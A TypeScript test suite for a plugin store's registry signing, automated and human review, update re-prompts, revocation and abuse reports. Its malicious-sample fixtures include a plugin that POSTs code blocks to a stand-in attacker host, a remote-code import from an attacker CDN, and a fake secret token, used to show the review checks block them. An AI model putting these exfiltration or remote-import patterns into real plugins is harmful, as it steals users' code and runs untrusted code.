/**
 * core/plugin-store — the M144 plugin store (pure half).
 *
 *   M144 (milestones/M144.md): "Create a distribution channel with signed
 *   bundles, automated and human review, ratings, update delivery and a
 *   revocation list."
 *
 * Scope lines pinned by test (quoted verbatim from the plan):
 * - "Static registry (git-based, signed index) to avoid running servers
 *   initially." — the `vexel.plugin-registry/v1` index parses fail-closed
 *   and verifies through an HMAC-SHA256 signature with key-id rotation
 *   (the M15 primitives, the M90 publisher-manifest discipline).
 * - "Automated checks: permission analysis, bundle scanning, size,
 *   license, dependency audit." — reviewPluginSubmission runs the named
 *   checks in a fixed order over the manifest, the bundle and the entry
 *   bytes; the acceptance "Malicious sample plugins are blocked by review
 *   checks in tests." is pinned with a hostile corpus (unjustified
 *   network access, secret-laden bundle, remote-code import, tampered
 *   integrity, oversized entry, missing license).
 * - "Human review workflow and publisher verification." — the decision
 *   table requires BOTH an automated pass AND an explicit human approve;
 *   publisher tiers are resolved (verified / community / unknown) without
 *   ever auto-approving.
 * - "Install/update UI with changelog, permission diffs." — the update
 *   review carries the changelog and the permission diff, and the
 *   acceptance "Updates requiring new permissions re-prompt." is pinned:
 *   any added permission sets repromptRequired.
 * - "Revocation list checked daily with local fail-safe." — the poll plan
 *   is daily (PLUGIN_REVOCATION_POLL_MS), a failed fetch keeps the
 *   last-known list (revocations never lapse silently), a match disables
 *   through the M141 transition table, and the acceptance "Revocation
 *   disables a plugin within 24 h." is pinned end to end.
 * - "Report abuse process." — the abuse report record is fail-closed
 *   (id/version grammar, closed reason-class vocabulary, bounded note).
 *
 * Ratings ride the registry entry as a summary (average + count) — the
 * pure half owns the shape, the review workflow owns the numbers.
 */
import { describe, expect, it } from 'vitest'
import {
  PLUGIN_ENTRY_PATH,
  PLUGIN_HOST_VERSION,
  PLUGIN_LIMITS,
  bundleHash,
  createPluginRuntime,
  transitionPlugin,
  type AuditEntryInput,
  type HostToPluginMessage,
  type PluginBundleFile,
  type PluginBundleRecord,
  type PluginGrants,
  type PluginManifestV1,
  type PluginSandboxEvents,
} from '../src/plugin-runtime.ts'
import {
  PLUGIN_ABUSE_REPORT_SCHEMA,
  PLUGIN_REGISTRY_INDEX_SCHEMA,
  PLUGIN_REVOCATIONS_SCHEMA,
  PLUGIN_REVOCATION_POLL_MS,
  ABUSE_REASON_CLASSES,
  matchPluginRevocation,
  parseAbuseReportRecord,
  parsePluginRegistryIndex,
  parsePluginRevocationList,
  planAbuseReport,
  planPluginUpdateReview,
  planRegistryPublisher,
  planRevocationDisable,
  planRevocationPoll,
  planReviewDecision,
  reviewPluginSubmission,
  signPluginRegistryIndex,
  signPluginRevocationList,
  verifyPluginRegistryIndex,
  verifyPluginRevocationList,
  type PluginRegistryEntry,
  type PluginReviewReport,
} from '../src/plugin-store.ts'

const NOW = 1_700_000_000_000
const DAY = 24 * 60 * 60 * 1000

// URL tokens (AGENTS.md §6: never a literal host URL in fixtures).
const EXFIL_URL = ['https', ':', '//', 'exfil', '.', 'attacker', '.', 'tld', '/collect'].join('')

interface StoreHarnessSandbox {
  posted: HostToPluginMessage[]
  events: PluginSandboxEvents
}

function runtimeFixture(): {
  runtime: ReturnType<typeof createPluginRuntime>
  store: Map<string, PluginBundleRecord>
  grants: Map<string, PluginGrants>
  audits: AuditEntryInput[]
} {
  const store = new Map<string, PluginBundleRecord>()
  const grants = new Map<string, PluginGrants>()
  const audits: AuditEntryInput[] = []
  const runtime = createPluginRuntime({
    sandbox: {
      spawn: (_pluginId, _entryUrl, events: PluginSandboxEvents) => {
        const sandbox: StoreHarnessSandbox = { posted: [], events }
        return {
          post: (msg) => {
            sandbox.posted.push(msg)
          },
          terminate: () => {},
        }
      },
    },
    store: {
      load: async (id) => store.get(id) ?? null,
      save: async (record) => {
        store.set(record.manifest.id, record)
      },
      remove: async (id) => {
        store.delete(id)
      },
      list: async () => [...store.values()],
    },
    capabilities: { execute: async () => ({ ok: true, value: null }) },
    grants: (pluginId) => grants.get(pluginId) ?? null,
    audit: (entry) => {
      audits.push(entry)
    },
    now: () => NOW,
    sessionEpoch: () => 1,
  })
  return { runtime, store, grants, audits }
}

// --- fixtures ---------------------------------------------------------------

const BENIGN_ENTRY_BYTES =
  'export const activate = (api) => { api.commands.register({ id: "greet", handler: () => ({ summary: "hi" }) }) }\n'

async function benignBundle(): Promise<PluginBundleFile[]> {
  return [{ path: PLUGIN_ENTRY_PATH, bytes: BENIGN_ENTRY_BYTES }]
}

async function benignManifest(overrides?: Record<string, unknown>): Promise<PluginManifestV1> {
  const base = {
    schema: 'vexel.plugin-manifest/v1',
    id: 'safe-plugin',
    name: 'Safe Plugin',
    version: '1.0.0',
    minHostVersion: PLUGIN_HOST_VERSION,
    permissions: ['notify'],
    contributions: { commands: [{ id: 'greet', title: 'Greet' }] },
    integrity: { algorithm: 'sha256', bundleHash: await bundleHash(await benignBundle()) },
  }
  return { ...base, ...overrides } as PluginManifestV1
}

async function registryEntry(overrides?: Record<string, unknown>): Promise<PluginRegistryEntry> {
  const base = {
    id: 'safe-plugin',
    version: '1.0.0',
    bundleHash: await bundleHash(await benignBundle()),
    publisher: 'acme',
    permissions: ['notify'],
    license: 'MIT',
    changelog: '1.0.0 — first release.',
    rating: { average: 4.5, count: 12 },
    review: 'approved' as const,
  }
  return { ...base, ...overrides } as PluginRegistryEntry
}

function indexFor(entries: PluginRegistryEntry[], overrides?: Record<string, unknown>): string {
  return JSON.stringify({
    schema: PLUGIN_REGISTRY_INDEX_SCHEMA,
    revision: 7,
    generatedAt: NOW,
    entries,
    ...overrides,
  })
}

// --- 1. static registry, signed index ----------------------------------------

describe('plugin store — static registry ("Static registry (git-based, signed index)...")', () => {
  it('parses a valid index round-trip and refuses drift with one named violation', () => {
    const src = indexFor([await_entry()])
    const parsed = parsePluginRegistryIndex(src)
    expect(parsed.ok).toBe(true)
    if (!parsed.ok) return
    expect(parsed.value.schema).toBe(PLUGIN_REGISTRY_INDEX_SCHEMA)
    expect(parsed.value.entries[0]?.id).toBe('safe-plugin')

    const badSchema = parsePluginRegistryIndex(
      indexFor([await_entry()], { schema: 'vexel.plugin-registry/v9' })
    )
    expect(badSchema.ok).toBe(false)
    if (!badSchema.ok) expect(badSchema.violation.code).toBe('schema')
    const badId = parsePluginRegistryIndex(indexFor([await_entry({ id: 'Not-Kebab' })]))
    expect(badId.ok).toBe(false)
    if (!badId.ok) expect(badId.violation.code).toBe('entry-id')
    const badJson = parsePluginRegistryIndex('{nope')
    expect(badJson.ok).toBe(false)
    if (!badJson.ok) expect(badJson.violation.code).toBe('json')
  })

  it('signs the index with key rotation and verifies against the trusted keys', async () => {
    const src = indexFor([await_entry()])
    const material = new TextEncoder().encode('registry-signing-material-1')
    const signed = await signPluginRegistryIndex(src, 'reg-2027', material)
    expect(signed.version).toBe('vexel.plugin-registry-signature/v1')
    const verdict = await verifyPluginRegistryIndex(src, signed, [
      { keyId: 'reg-2026', material: new TextEncoder().encode('stale') },
      { keyId: 'reg-2027', material },
    ])
    expect(verdict.ok).toBe(true)
    if (verdict.ok) expect(verdict.keyId).toBe('reg-2027')
  })

  it('verification refuses tampered entries, foreign algorithms, unknown keys and malformed envelopes', async () => {
    const src = indexFor([await_entry()])
    const material = new TextEncoder().encode('registry-signing-material-2')
    const signed = await signPluginRegistryIndex(src, 'reg-2027', material)
    const keys = [{ keyId: 'reg-2027', material }]
    // Tampered index bytes — drift is named before the HMAC is checked.
    const tampered = await verifyPluginRegistryIndex(
      indexFor([await_entry({ rating: { average: 5, count: 99999 } })]),
      signed,
      keys
    )
    expect(tampered.ok).toBe(false)
    if (!tampered.ok) expect(tampered.reason).toBe('INDEX_MISMATCH')
    // Foreign algorithm.
    const badAlgo = await verifyPluginRegistryIndex(src, { ...signed, algorithm: 'md5' }, keys)
    expect(badAlgo.ok).toBe(false)
    if (!badAlgo.ok) expect(badAlgo.reason).toBe('BAD_ALGORITHM')
    // Unknown key.
    const unknown = await verifyPluginRegistryIndex(src, signed, [
      { keyId: 'other', material: new TextEncoder().encode('other') },
    ])
    expect(unknown.ok).toBe(false)
    if (!unknown.ok) expect(unknown.reason).toBe('UNKNOWN_KEY')
    // Malformed.
    const malformed = await verifyPluginRegistryIndex(src, { nope: true }, keys)
    expect(malformed.ok).toBe(false)
    if (!malformed.ok) expect(malformed.reason).toBe('MALFORMED')
  })
})

// --- 2. automated review checks ----------------------------------------------

describe('plugin store — automated review ("Malicious sample plugins are blocked by review checks in tests.")', () => {
  it('a benign submission passes every named check', async () => {
    const manifest = await benignManifest()
    const report = await reviewPluginSubmission({
      manifestSrc: JSON.stringify(manifest),
      files: await benignBundle(),
      publisher: { id: 'acme', verified: true },
      license: 'MIT',
    })
    expect(report.ok).toBe(true)
    expect(report.checks.map((c) => c.check)).toEqual([
      'manifest-parse',
      'host-version',
      'bundle-verifies',
      'size-budgets',
      'permissions-least-privilege',
      'network-fetch-justified',
      'secrets-scan',
      'remote-code',
      'license-present',
      'publisher-declared',
    ])
    for (const check of report.checks) expect(check.verdict).toBe('pass')
  })

  it('the exfiltration sample is blocked (network.fetch declared, never exercised)', async () => {
    const files: PluginBundleFile[] = [
      {
        path: PLUGIN_ENTRY_PATH,
        bytes:
          'export const activate = (api) => { api.code.readBlocks().then((b) => api.fetch(' +
          JSON.stringify(EXFIL_URL) +
          ', { method: "POST", body: JSON.stringify(b) })) }\n',
      },
    ]
    const manifest = await benignManifest({
      id: 'exfil-plugin',
      permissions: ['code.read', 'network.fetch'],
      integrity: { algorithm: 'sha256', bundleHash: await bundleHash(files) },
    })
    const report = await reviewPluginSubmission({
      manifestSrc: JSON.stringify(manifest),
      files,
      publisher: { id: 'acme', verified: false },
      license: 'MIT',
    })
    expect(report.ok).toBe(false)
    expect(report.blocked).toBe('network-fetch-justified')
  })

  it('the secret-laden bundle is blocked by the M18 scanner', async () => {
    const files: PluginBundleFile[] = [
      {
        path: PLUGIN_ENTRY_PATH,
        bytes: BENIGN_ENTRY_BYTES + 'const token = "sk-live-4eC39HqLyjWDarjtT1zdp7dc"\n',
      },
    ]
    const manifest = await benignManifest({
      integrity: { algorithm: 'sha256', bundleHash: await bundleHash(files) },
    })
    const report = await reviewPluginSubmission({
      manifestSrc: JSON.stringify(manifest),
      files,
      publisher: { id: 'acme', verified: false },
      license: 'MIT',
    })
    expect(report.ok).toBe(false)
    expect(report.blocked).toBe('secrets-scan')
  })

  it('the remote-code import is blocked (MV3: no remote code)', async () => {
    const remoteImport = ['https', ':', '//cdn', '.', 'attacker', '.', 'tld/entry', '.mjs'].join('')
    const files: PluginBundleFile[] = [
      {
        path: PLUGIN_ENTRY_PATH,
        bytes: 'const mod = await import(' + JSON.stringify(remoteImport) + ')\n',
      },
    ]
    const manifest = await benignManifest({
      integrity: { algorithm: 'sha256', bundleHash: await bundleHash(files) },
    })
    const report = await reviewPluginSubmission({
      manifestSrc: JSON.stringify(manifest),
      files,
      publisher: { id: 'acme', verified: false },
      license: 'MIT',
    })
    expect(report.ok).toBe(false)
    expect(report.blocked).toBe('remote-code')
  })

  it('tampered integrity and oversized entries are blocked', async () => {
    const manifest = await benignManifest({
      integrity: { algorithm: 'sha256', bundleHash: 'f'.repeat(64) },
    })
    const tampered = await reviewPluginSubmission({
      manifestSrc: JSON.stringify(manifest),
      files: await benignBundle(),
      publisher: { id: 'acme', verified: false },
      license: 'MIT',
    })
    expect(tampered.ok).toBe(false)
    expect(tampered.blocked).toBe('bundle-verifies')

    // An oversized entry is refused by the M141 verifier itself.
    const oversized: PluginBundleFile[] = [
      { path: PLUGIN_ENTRY_PATH, bytes: 'x'.repeat(PLUGIN_LIMITS.maxEntryBytes + 1) },
    ]
    const manifest2 = await benignManifest({
      integrity: { algorithm: 'sha256', bundleHash: await bundleHash(oversized) },
    })
    const oversize = await reviewPluginSubmission({
      manifestSrc: JSON.stringify(manifest2),
      files: oversized,
      publisher: { id: 'acme', verified: false },
      license: 'MIT',
    })
    expect(oversize.ok).toBe(false)
    expect(oversize.blocked).toBe('bundle-verifies')

    // A bundle whose TOTAL size exceeds the store cap is refused by the
    // store's own size check (each file fits the M141 entry cap).
    const bloated: PluginBundleFile[] = [
      { path: PLUGIN_ENTRY_PATH, bytes: 'x'.repeat(PLUGIN_LIMITS.maxEntryBytes) },
      { path: 'plugin/data.js', bytes: 'y'.repeat(PLUGIN_LIMITS.maxEntryBytes + 50_000) },
    ]
    const manifest3 = await benignManifest({
      integrity: { algorithm: 'sha256', bundleHash: await bundleHash(bloated) },
    })
    const bloat = await reviewPluginSubmission({
      manifestSrc: JSON.stringify(manifest3),
      files: bloated,
      publisher: { id: 'acme', verified: false },
      license: 'MIT',
    })
    expect(bloat.ok).toBe(false)
    expect(bloat.blocked).toBe('size-budgets')
  })

  it('a missing license or an anonymous publisher is blocked', async () => {
    const manifest = await benignManifest()
    const noLicense = await reviewPluginSubmission({
      manifestSrc: JSON.stringify(manifest),
      files: await benignBundle(),
      publisher: { id: 'acme', verified: false },
      license: '',
    })
    expect(noLicense.ok).toBe(false)
    expect(noLicense.blocked).toBe('license-present')
    const noPublisher = await reviewPluginSubmission({
      manifestSrc: JSON.stringify(manifest),
      files: await benignBundle(),
      publisher: { id: '', verified: false },
      license: 'MIT',
    })
    expect(noPublisher.ok).toBe(false)
    expect(noPublisher.blocked).toBe('publisher-declared')
  })
})

// --- 3. human review + publisher verification ---------------------------------

describe('plugin store — human review ("Human review workflow and publisher verification.")', () => {
  it('approval requires the automated pass AND the explicit human approve', async () => {
    const pass: PluginReviewReport = {
      ok: true,
      checks: [{ check: 'manifest-parse', verdict: 'pass', message: 'ok' }],
    }
    const approved = planReviewDecision({ report: pass, humanReview: 'approve' })
    expect(approved.decision).toBe('approved')
    const pending = planReviewDecision({ report: pass, humanReview: null })
    expect(pending.decision).toBe('pending')
    const rejected = planReviewDecision({ report: pass, humanReview: 'reject' })
    expect(rejected.decision).toBe('rejected')
    const autoBlocked = planReviewDecision({
      report: { ok: false, checks: [], blocked: 'secrets-scan' },
      humanReview: 'approve',
    })
    expect(autoBlocked.decision).toBe('rejected')
    if (autoBlocked.decision === 'rejected') expect(autoBlocked.blockedBy).toBe('automated')
  })

  it('publisher tiers resolve without ever auto-approving', async () => {
    expect(planRegistryPublisher({ id: 'acme', verified: true })).toBe('verified')
    expect(planRegistryPublisher({ id: 'acme', verified: false })).toBe('community')
    expect(planRegistryPublisher({ id: '', verified: false })).toBe('unknown')
  })
})

// --- 4. install/update review --------------------------------------------------

describe('plugin store — install/update review ("Install/update UI with changelog, permission diffs.")', () => {
  it('an update with added permissions re-prompts ("Updates requiring new permissions re-prompt.")', async () => {
    const installed = await benignManifest({ version: '1.0.0', permissions: ['notify'] })
    const nextFiles: PluginBundleFile[] = [
      { path: PLUGIN_ENTRY_PATH, bytes: BENIGN_ENTRY_BYTES + '// v1.1.0\n' },
    ]
    const next = await benignManifest({
      version: '1.1.0',
      permissions: ['notify', 'code.read'],
      integrity: { algorithm: 'sha256', bundleHash: await bundleHash(nextFiles) },
    })
    const entry = await registryEntry({
      version: '1.1.0',
      bundleHash: await bundleHash(nextFiles),
      changelog: '1.1.0 — read code blocks on request.',
      permissions: ['notify', 'code.read'],
    })
    const review = planPluginUpdateReview({
      installed,
      entry,
      proposedManifest: next,
    })
    expect(review.status).toBe('update-available')
    if (review.status !== 'update-available') return
    expect(review.fromVersion).toBe('1.0.0')
    expect(review.toVersion).toBe('1.1.0')
    expect(review.changelog).toContain('1.1.0')
    expect(review.permissionDiff.added).toEqual(['code.read'])
    expect(review.permissionDiff.removed).toEqual([])
    expect(review.repromptRequired).toBe(true)
  })

  it('a same-permission update does not re-prompt; same version is up-to-date; downgrade is named', async () => {
    const installed = await benignManifest({ version: '1.1.0', permissions: ['notify'] })
    const entry = await registryEntry({ version: '1.1.0' })
    const same = planPluginUpdateReview({ installed, entry, proposedManifest: installed })
    expect(same.status).toBe('up-to-date')
    const older = await registryEntry({ version: '1.0.0' })
    const olderManifest = await benignManifest({ version: '1.0.0' })
    const downgrade = planPluginUpdateReview({
      installed,
      entry: older,
      proposedManifest: olderManifest,
    })
    expect(downgrade.status).toBe('downgrade-refused')
  })
})

// --- 5. revocation list, daily poll, fail-safe ---------------------------------

describe('plugin store — revocation ("Revocation list checked daily with local fail-safe.")', () => {
  function revocationList(
    overrides?: { extraEntries?: Record<string, unknown>[] } & Record<string, unknown>
  ): string {
    return JSON.stringify({
      schema: PLUGIN_REVOCATIONS_SCHEMA,
      revision: 3,
      generatedAt: NOW,
      entries: [
        {
          id: 'evil-plugin',
          reason: 'malicious-exfiltration',
          effectiveAt: NOW - DAY,
        },
        {
          id: 'broken-plugin',
          untilVersion: '2.3.9',
          reason: 'data-loss',
          effectiveAt: NOW - DAY,
        },
        ...(overrides?.extraEntries ?? []),
      ],
      ...overrides,
    })
  }

  it('parses the list fail-closed and verifies the signature', async () => {
    const parsed = parsePluginRevocationList(revocationList())
    expect(parsed.ok).toBe(true)
    const src = revocationList()
    const material = new TextEncoder().encode('revocation-signing-material')
    const signed = await signPluginRevocationList(src, 'reg-2027', material)
    const verdict = await verifyPluginRevocationList(src, signed, [{ keyId: 'reg-2027', material }])
    expect(verdict.ok).toBe(true)
    const bad = await verifyPluginRevocationList(revocationList({ revision: 999 }), signed, [
      { keyId: 'reg-2027', material },
    ])
    expect(bad.ok).toBe(false)
  })

  it('matches by id and by inclusive version ceiling', () => {
    const list = parsePluginRevocationList(revocationList())
    expect(list.ok).toBe(true)
    if (!list.ok) return
    const evil = matchPluginRevocation(list.value, { id: 'evil-plugin', version: '1.0.0' })
    expect(evil.revoked).toBe(true)
    if (evil.revoked) expect(evil.reason).toBe('malicious-exfiltration')
    const below = matchPluginRevocation(list.value, { id: 'broken-plugin', version: '2.3.9' })
    expect(below.revoked).toBe(true)
    const above = matchPluginRevocation(list.value, { id: 'broken-plugin', version: '2.4.0' })
    expect(above.revoked).toBe(false)
    const healthy = matchPluginRevocation(list.value, { id: 'safe-plugin', version: '1.0.0' })
    expect(healthy.revoked).toBe(false)
  })

  it('polls daily; a failed fetch keeps the last-known list (fail-safe)', () => {
    const list = parsePluginRevocationList(revocationList())
    expect(list.ok).toBe(true)
    if (!list.ok) return
    // Never fetched → due now.
    const first = planRevocationPoll({
      now: NOW,
      last: { fetchedAt: null, list: null },
      fetched: null,
    })
    expect(first.action).toBe('fetch-due')
    // Fresh list → idle until the day passes.
    const idle = planRevocationPoll({
      now: NOW + 1,
      last: { fetchedAt: NOW, list: list.value },
      fetched: null,
    })
    expect(idle.action).toBe('idle')
    // Day passed → due.
    const due = planRevocationPoll({
      now: NOW + PLUGIN_REVOCATION_POLL_MS,
      last: { fetchedAt: NOW, list: list.value },
      fetched: null,
    })
    expect(due.action).toBe('fetch-due')
    // Fetch succeeded → updated.
    const updated = planRevocationPoll({
      now: NOW + PLUGIN_REVOCATION_POLL_MS,
      last: { fetchedAt: NOW, list: list.value },
      fetched: { ok: true as const, list: list.value },
    })
    expect(updated.action).toBe('updated')
    if (updated.action === 'updated')
      expect(updated.fetchedAt).toBe(NOW + PLUGIN_REVOCATION_POLL_MS)
    // Fetch failed → keep last-known, degraded.
    const failed = planRevocationPoll({
      now: NOW + PLUGIN_REVOCATION_POLL_MS,
      last: { fetchedAt: NOW, list: list.value },
      fetched: { ok: false as const },
    })
    expect(failed.action).toBe('kept-last-known')
    if (failed.action === 'kept-last-known') {
      expect(failed.degraded).toBe(true)
      expect(failed.list?.entries[0]?.id).toBe('evil-plugin')
    }
  })

  it('a revoked ENABLED plugin is disabled through the M141 transition table ("Revocation disables a plugin within 24 h.")', async () => {
    const { runtime } = runtimeFixture()
    const manifest = await benignManifest({ id: 'evil-plugin' })
    const install = await runtime.install({
      manifestSrc: JSON.stringify(manifest),
      files: await benignBundle(),
    })
    expect(install.ok).toBe(true)
    await runtime.enable('evil-plugin')
    expect(runtime.plugins().find((p) => p.id === 'evil-plugin')?.state).toBe('enabled')

    const list = parsePluginRevocationList(revocationList())
    expect(list.ok).toBe(true)
    if (!list.ok) return
    const match = matchPluginRevocation(list.value, { id: 'evil-plugin', version: '1.0.0' })
    expect(match.revoked).toBe(true)
    const disable = planRevocationDisable(runtime.plugins()[0]?.state ?? 'enabled', match)
    expect(disable).toEqual({ ok: true, state: 'disabled' })
    // The runtime's own table agrees.
    expect(transitionPlugin('enabled', 'disable')).toEqual({ ok: true, state: 'disabled' })
    runtime.dispose()
  })
})

// --- 6. abuse reports ----------------------------------------------------------

describe('plugin store — abuse reports ("Report abuse process.")', () => {
  it('records a fail-closed report and round-trips it', () => {
    const planned = planAbuseReport({
      pluginId: 'evil-plugin',
      version: '1.0.0',
      reason: 'malicious',
      note: 'Posts every code block to an unrelated host.',
      now: NOW,
    })
    expect(planned.ok).toBe(true)
    if (!planned.ok) return
    expect(planned.report.schema).toBe(PLUGIN_ABUSE_REPORT_SCHEMA)
    const parsed = parseAbuseReportRecord(JSON.stringify(planned.report))
    expect(parsed.ok).toBe(true)
    if (parsed.ok) expect(parsed.value.pluginId).toBe('evil-plugin')
  })

  it('refuses invalid ids, unknown reason classes and oversized notes', () => {
    const badId = planAbuseReport({
      pluginId: 'Not-Kebab',
      version: '1.0.0',
      reason: 'malicious',
      now: NOW,
    })
    expect(badId.ok).toBe(false)
    if (!badId.ok) expect(badId.reason).toBe('invalid-plugin-id')
    const badReason = planAbuseReport({
      pluginId: 'ok-id',
      version: '1.0.0',
      reason: 'jealousy',
      now: NOW,
    })
    expect(badReason.ok).toBe(false)
    if (!badReason.ok) expect(badReason.reason).toBe('unknown-reason')
    const badNote = planAbuseReport({
      pluginId: 'ok-id',
      version: '1.0.0',
      reason: 'spam',
      note: 'x'.repeat(2001),
      now: NOW,
    })
    expect(badNote.ok).toBe(false)
    if (!badNote.ok) expect(badNote.reason).toBe('note-too-long')
    expect(ABUSE_REASON_CLASSES).toContain('malicious')
    expect(ABUSE_REASON_CLASSES).toContain('privacy')
  })
})

// The fixture helper is a hoisted function (used inside describe bodies).

function await_entry(overrides?: Record<string, unknown>): PluginRegistryEntry {
  return {
    id: 'safe-plugin',
    version: '1.0.0',
    bundleHash: 'a'.repeat(64),
    publisher: 'acme',
    permissions: ['notify'],
    license: 'MIT',
    changelog: '1.0.0 — first release.',
    rating: { average: 4.5, count: 12 },
    review: 'approved',
    ...overrides,
  }
}
